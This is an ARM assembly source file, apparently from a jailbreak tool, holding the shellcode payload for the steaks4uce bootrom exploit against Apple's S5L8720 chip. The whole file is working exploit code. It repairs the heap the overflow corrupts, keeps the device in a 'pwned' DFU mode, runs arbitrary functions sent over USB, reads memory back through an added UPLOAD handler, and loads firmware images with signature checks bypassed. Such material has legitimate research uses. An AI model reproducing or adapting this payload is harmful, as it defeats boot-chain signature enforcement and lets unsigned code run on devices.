@ steaks4uce-shellcode.S
@ Author: axi0mX (from ipwndfu, GPLv3). Modified for pwnagetool.
@ Shellcode for steaks4uce exploit with minor improvements:
@ * reports PWND:[steaks4uce] in USB serial number string
@ pwnagetool: rebuild the heap the overflow corrupts, and add the DFU UPLOAD the
@ S5L8720 ROM lacks, so exec commands work more than once and can return results.

.text

.pool
.set clean_data_cache,              0xBAD0000a
.set invalidate_instruction_cache,  0xBAD00006
.set usb_shutdown,                  0xBAD00005
.set free,                          0xBAD00011
.set memz_create,                   0xBAD00013
.set memz_destroy,                  0xBAD00015
.set image3_create_struct,          0xBAD00018
.set image3_load_continue,          0xBAD00019
.set image3_load_fail,              0xBAD0001a
.set usb_wait_for_image,            0xBAD0000d
.set jump_to,                       0xBAD00014
.set nor_power_on,                  0xBAD00002
.set nor_init,                      0xBAD00003
.set usb_destroy,                   0xBAD00004
.set memmove,                       0xBAD00009
.set strlcat,                       0xBAD0000c

.set gLeakingDFUBuffer,             0xBAD00010
.set gVersionString,                0xBAD0000b

.set RELOCATE_SHELLCODE_ADDRESS,    0xBAD00007
.set RELOCATE_SHELLCODE_SIZE,       0xBAD00008
.set MAIN_STACK_ADDRESS,            0xBAD00001
.set LOAD_ADDRESS,                  0xBAD0000e
.set MAX_SIZE,                      0xBAD0000f
.set EXEC_MAGIC,                    0xBAD00012
.set IMAGE3_LOAD_SP_OFFSET,         0xBAD00016
.set IMAGE3_LOAD_STRUCT_OFFSET,     0xBAD00017

.set heap_bins,                     0xBAD0001b
.set heap_count,                    0xBAD0001c
.set memset,                        0xBAD0001d
.set heap_base,                     0xBAD0001e
.set heap_size,                     0xBAD0001f
.set heap_add_chunk,                0xBAD00020

.set usb_dfu_set_status,            0xBAD00021
.set malloc,                        0xBAD00022
.set usb_core_init,                 0xBAD00023
.set usb_core_start,                0xBAD00024
.set rom_request_handler,           0xBAD00025
.set rom_data_callback,             0xBAD00026
.set rom_done_callback,             0xBAD00027
.set ep0_send,                      0xBAD00028
.set ep0_queue,                     0xBAD00029
.set rom_desc_a,                    0xBAD0002a
.set rom_desc_b,                    0xBAD0002b
.set usb_state,                     0xBAD0002c

@ usb_state field offsets (the ROM's usb_wait_for_image globals)
.set ST_RESULT,                     0x20
.set ST_LOAD,                       0x24
.set ST_MAX,                        0x28
.set ST_UNK,                        0x2c
.set ST_CALLBACKS,                  0x34
.set ST_REQBUF,                     0x54
.set ST_DONE,                       0x5c

.global _start

.code 16
_start:
    B   pwned_dfu_start                        @ goto pwned_dfu_start
    NOP
    NOP
    NOP
    NOP
    NOP
    NOP
    NOP
    NOP
    NOP

pwned_dfu_start:
    LDR R0, =MAIN_STACK_ADDRESS
    MOV SP, R0                                  @ SP = MAIN_STACK_ADDRESS

    LDR R3, =usb_destroy
    BLX R3                                      @ usb_destroy()

    LDR R3, =usb_shutdown
    BLX R3                                      @ usb_shutdown()

    LDR R0, =heap_bins
    MOV R1, #0
    MOV R2, #128
    LDR R3, =memset
    BLX R3                                      @ memset(heap_bins, 0, 32 * 4)

    MOV R1, #0
    LDR R0, =heap_count
    STR R1, [R0]                                @ heap_count = 0
    LDR R0, =gLeakingDFUBuffer
    STR R1, [R0]                                @ gLeakingDFUBuffer = 0 (it pointed into the old heap)

    LDR R0, =heap_base
    LDR R1, =heap_size
    LDR R3, =heap_add_chunk
    BLX R3                                      @ heap_add_chunk(heap_base, heap_size)

    MOV R0, #1
    MOV R1, #1
    MOV R2, #0
    LDR R3, =nor_power_on
    BLX R3                                      @ nor_power_on(1, 1, 0)

    MOV R0, #0
    LDR R3, =nor_init
    BLX R3                                      @ nor_init(0)

    LDR R3, =invalidate_instruction_cache
    BLX R3                                      @ invalidate_instruction_cache()

relocate_shellcode:
    MOV R1, PC
    SUB R1, R1, #4                              @ R1 = PC - 4

    LDR R0, =RELOCATE_SHELLCODE_ADDRESS
    CMP R0, R1
    BEQ pwned_dfu_loop                          @ if (R1 == RELOCATE_SHELLCODE_ADDRESS) goto pwned_dfu_loop

    LDR R2, =RELOCATE_SHELLCODE_SIZE
    LDR R3, =memmove
    BLX R3                                      @ memmove(RELOCATE_SHELLCODE_ADDRESS, R1, RELOCATE_SHELLCODE_SIZE)

    LDR R3, =RELOCATE_SHELLCODE_ADDRESS
    ADD R3, R3, #1
    BX R3                                       @ goto (RELOCATE_SHELLCODE_ADDRESS + 1)

pwned_dfu_loop:
    LDR R3, =clean_data_cache
    BLX R3                                      @ clean_data_cache()

    LDR R0, =gVersionString
    ADR R1, PWND_STRING
    MOV R2, #40
    LDR R3, =strlcat                            /* TODO: do this in a more reasonable way */
    BLX R3                                      @ strlcat(gVersionString, PWND_STRING, 40)

    LDR R0, =LOAD_ADDRESS
    LDR R1, =MAX_SIZE
    BL pwn_wait_for_image                       @ R0 = pwn_wait_for_image(LOAD_ADDRESS, MAX_SIZE)

    MOV R4, R0                                  @ R4 = R0

    LDR R1, =gLeakingDFUBuffer
    LDR R0, [R1]                                @ R0 = gLeakingDFUBuffer

    MOV R2, #0
    STR R2, [R1]                                @ gLeakingDFUBuffer = 0

    LDR R3, =free
    BLX R3                                      @ free(R0)

    CMP R4, #0
    BLT pwned_dfu_loop                          @ if (R4 < 0) goto pwned_dfu_loop

    LDR R5, =LOAD_ADDRESS
    LDR R0, [R5]                                @ R0 = LOAD_ADDRESS[0]

    LDR R1, =EXEC_MAGIC
    CMP R0, R1
    BNE pwned_dfu_not_exec_magic                @ if (R0 != EXEC_MAGIC) goto pwned_dfu_not_exec_magic

    LDR R0, [R5, #0x8]                          @ R0 = LOAD_ADDRESS[2]      /* arg1 */

    LDR R1, [R5, #0xC]                          @ R1 = LOAD_ADDRESS[3]      /* arg2 */

    LDR R2, [R5, #0x10]                         @ R2 = LOAD_ADDRESS[4]      /* arg3 */

    LDR R3, [R5, #0x14]                         @ R3 = LOAD_ADDRESS[5]      /* arg4 */

    LDR R4, [R5, #0x18]
    STR R4, [SP]                                @ SP[0] = LOAD_ADDRESS[6]   /* arg5 */

    LDR R4, [R5, #0x1C]
    STR R4, [SP, #0x4]                          @ SP[1] = LOAD_ADDRESS[7]   /* arg6 */

    LDR R4, [R5, #0x20]
    STR R4, [SP, #0x8]                          @ SP[2] = LOAD_ADDRESS[8]   /* arg7 */

    LDR R4, [R5, #0x4]
    BLX R4                                      @ R0 = LOAD_ADDRESS[1](R0, R1, R2, R3, SP[0], SP[1], SP[2])

    STR R0, [R5, #4]                            @ LOAD_ADDRESS[1] = R0

    MOV R1, #0
    STR R1, [R5]                                @ LOAD_ADDRESS[0] = 0

    B pwned_dfu_loop                            @ goto pwned_dfu_loop

pwned_dfu_not_exec_magic:
    LDR R0, =LOAD_ADDRESS
    MOV R1, R4
    MOV R2, #0
    LDR R3, =memz_create
    BLX R3                                      @ R0 = memz_create(LOAD_ADDRESS, R4, 0)

    CMP R0, #0
    BEQ pwned_dfu_loop                          @ if (R0 == 0) goto pwned_dfu_loop /* out of memory :-| */

    LDR R3, =LOAD_ADDRESS
    STR R3, [SP]                                @ SP[0] = LOAD_ADDRESS

    STR R4, [SP, #4]                            @ SP[1] = R4

    MOV R4, R0                                  @ R4 = R0

    MOV R1, SP
    ADD R2, SP, #4
    BL image3_load_no_signature_check           @ R0 = image3_load_no_signature_check(R0, &SP[0], &SP[1])

    CMP R0, #0
    BNE load_failed                             @ if (R0 != 0) goto load_failed

    LDR R1, =LOAD_ADDRESS
    MOV R2, #0
    LDR R3, =jump_to
    BLX R3                                      @ jump_to(0, LOAD_ADDRESS, 0)

    /* jump_to should never return */

load_failed:
    MOV R0, R4
    LDR R3, =memz_destroy
    BLX R3                                      @ memz_destroy(R4)

    B pwned_dfu_loop                            @ goto pwned_dfu_loop

image3_load_no_signature_check:
    PUSH {R4-R7, LR}                            @ push_registers(R4, R5, R6, R7, LR)

    MOV R6, R11
    MOV R5, R10
    MOV R4, R8
    PUSH {R4-R6}                                @ push_registers(R8, R10, R11)

    ADD R7, SP, #0x18                           @ R7 = SP - 0x18

    LDR R4, =IMAGE3_LOAD_SP_OFFSET
    MOV R5, SP
    SUB R5, R5, R4
    MOV SP, R5                                  @ SP = SP - IMAGE3_LOAD_SP_OFFSET

    MOV R3, #0
    LDR R4, =IMAGE3_LOAD_STRUCT_OFFSET
    ADD R4, R5, R4
    STR R3, [R4]                                @ *(SP + IMAGE3_LOAD_STRUCT_OFFSET) = 0

    STR R2, [SP, #0x10]                         @ SP[4] = R2

    STR R1, [SP, #0x14]                         @ SP[5] = R1

    STR R3, [SP, #0x18]                         @ SP[6] = 0

    LDR R6, [R1]                                @ R6 = *R1

    MOV R10, R1                                 @ R10 = R1

    MOV R11, R3                                 @ R11 = 0

    LDR R1, =MAX_SIZE
    MOV R8, R1                                  @ R8 = MAX_SIZE

    LDR R2, [R0, #4]
    CMP R2, R1
    BGT img3_fail                               @ if (R0[1] > MAX_SIZE) goto img3_fail

    MOV R8, R2                                  @ R8 = R0[1]

    MOV R0, R4
    MOV R1, R6
    LDR R4, =image3_create_struct
    BLX R4
    MOV R4, R0                                  @ R4 = image3_create_struct(SP + IMAGE3_LOAD_STRUCT_OFFSET, R6, R8, 0)

    LDR R3, =image3_load_continue               @ R3 = image3_load_continue

    CMP R4, #0
    BEQ img3_branch_R3                          @ if (R4 == 0) goto img3_branch_R3

img3_fail:
    MOV R4, #1                                  @ R4 = 1

    LDR R3, =image3_load_fail                   @ R3 = image3_load_fail

img3_branch_R3:
    BX R3                                       @ goto R3

@ Copy of the ROM's usb_wait_for_image that installs pwn_request_handler.
.align 2
pwn_wait_for_image:
    PUSH {R4-R7, LR}
    MOV R6, R0                                  @ R6 = load address
    MOV R7, R1                                  @ R7 = max size

    LDR R4, =usb_state
    MOV R3, #7
    STRB R3, [R4, #0]
    MOV R3, #0x21
    STRB R3, [R4, #1]
    MOV R3, #1
    STRB R3, [R4, #2]
    MOV R3, #10
    STRB R3, [R4, #3]
    MOV R3, #0
    STRB R3, [R4, #4]
    STRB R3, [R4, #5]
    MOV R3, #8
    STRB R3, [R4, #6]                           @ 7-byte DFU functional descriptor

    MOV R5, R4
    ADD R5, #7                                  @ R5 = configuration descriptor buffer
    MOV R0, R5
    LDR R1, =rom_desc_a
    MOV R2, #9
    LDR R3, =memmove
    BLX R3
    MOV R0, R5
    ADD R0, #9
    LDR R1, =rom_desc_b
    MOV R2, #9
    LDR R3, =memmove
    BLX R3
    MOV R0, R5
    ADD R0, #18
    LDR R1, =usb_state
    MOV R2, #7
    LDR R3, =memmove
    BLX R3

    MOV R0, #0
    MOV R1, #50
    MOV R2, #2
    MOV R3, #0
    LDR R4, =usb_dfu_set_status
    BLX R4                                      @ usb_dfu_set_status(0, 50, dfuIDLE, 0)

    LDR R4, =usb_state
    MOV R0, #1
    NEG R0, R0
    STR R0, [R4, #ST_RESULT]                    @ result = -1
    STR R6, [R4, #ST_LOAD]
    MOV R0, #0
    STR R0, [R4, #ST_DONE]
    STR R7, [R4, #ST_MAX]
    STR R0, [R4, #ST_UNK]

    MOV R0, #10
    LDR R3, =malloc
    BLX R3
    LDR R4, =usb_state
    STR R0, [R4, #ST_REQBUF]                    @ request buffer = malloc(10)

    MOV R0, R5
    MOV R1, #0
    MOV R2, #0
    LDR R3, =usb_core_init
    BLX R3                                      @ usb_core_init(descriptors, 0, 0)

    LDR R4, =usb_state
    MOV R0, R4
    ADD R0, #ST_CALLBACKS
    ADR R3, pwn_request_handler
    ADD R3, #1
    STR R3, [R0, #0]
    LDR R3, =rom_data_callback
    STR R3, [R0, #4]
    LDR R3, =rom_done_callback
    STR R3, [R0, #20]
    LDR R3, =usb_core_start
    BLX R3

    LDR R4, =usb_state
pwn_wait_done:
    LDR R3, [R4, #ST_DONE]
    CMP R3, #0
    BEQ pwn_wait_done                           @ wait for the image (set from the USB interrupt)

    LDR R3, =usb_shutdown
    BLX R3
    LDR R4, =usb_state
    LDR R0, [R4, #ST_REQBUF]
    LDR R3, =free
    BLX R3
    LDR R4, =usb_state
    LDR R0, [R4, #ST_RESULT]
    POP {R4-R7, PC}

@ UPLOAD returns the start of LOAD_ADDRESS (max 0x100, the EP0 buffer); the rest goes
@ to the ROM handler, whose R1 out-param (OUT data buffer) must arrive intact.
.align 2
pwn_request_handler:
    PUSH {R1, R2}
    LDRB R1, [R0, #0]
    CMP R1, #0xA1
    BNE pwn_request_rom
    LDRB R1, [R0, #1]
    CMP R1, #2
    BNE pwn_request_rom
    POP {R1, R2}

    PUSH {R4, LR}
    MOV R4, R0
    LDRB R1, [R4, #2]
    LDRB R2, [R4, #3]
    AND R1, R2
    CMP R1, #0xFF
    BNE pwn_upload
    BL pwn_fast_exec                            @ wValue 0xFFFF: run the command in place
pwn_upload:
    MOV R0, R4
    LDRB R1, [R0, #6]
    LDRB R2, [R0, #7]
    LSL R2, R2, #8
    ORR R1, R2                                  @ R1 = wLength
    MOV R2, #1
    LSL R2, R2, #8                              @ R2 = 0x100
    CMP R1, R2
    BLS pwn_upload_len_ok
    MOV R1, R2
pwn_upload_len_ok:
    LDR R0, =LOAD_ADDRESS
    MOV R2, #0
    LDR R3, =ep0_send
    BLX R3                                      @ R0 = ep0_send(LOAD_ADDRESS, len, 0)
    CMP R0, #0
    BEQ pwn_upload_fail
    LDR R3, =ep0_queue
    BLX R3                                      @ ep0_queue(R0)
    MOV R0, #0
    POP {R4, PC}
pwn_upload_fail:
    MOV R0, #1
    NEG R0, R0
    POP {R4, PC}

pwn_request_rom:
    POP {R1, R2}
    LDR R3, =rom_request_handler
    BX R3

@ Exec without leaving DFU: same ABI as the main loop's exec, then byte counter 0 and dfuIDLE
@ so the next command lands at LOAD_ADDRESS.
.align 2
pwn_fast_exec:
    PUSH {R4-R7, LR}
    LDR R5, =LOAD_ADDRESS
    LDR R0, [R5]
    LDR R1, =EXEC_MAGIC
    CMP R0, R1
    BNE pwn_fast_reset
    SUB SP, #12
    LDR R0, [R5, #0x18]
    STR R0, [SP]
    LDR R0, [R5, #0x1C]
    STR R0, [SP, #4]
    LDR R0, [R5, #0x20]
    STR R0, [SP, #8]
    LDR R0, [R5, #0x8]
    LDR R1, [R5, #0xC]
    LDR R2, [R5, #0x10]
    LDR R3, [R5, #0x14]
    LDR R4, [R5, #0x4]
    BLX R4
    ADD SP, #12
    STR R0, [R5, #4]
    MOV R1, #0
    STR R1, [R5]
pwn_fast_reset:
    LDR R4, =usb_state
    MOV R0, #0
    STR R0, [R4, #ST_UNK]                       @ total_received = 0
    MOV R1, #50
    MOV R2, #2
    MOV R3, #0
    LDR R4, =usb_dfu_set_status
    BLX R4                                      @ usb_dfu_set_status(0, 50, dfuIDLE, 0)
    POP {R4-R7, PC}

.align 2

PWND_STRING:
.ascii "] PWND:[steaks4uce\x00"
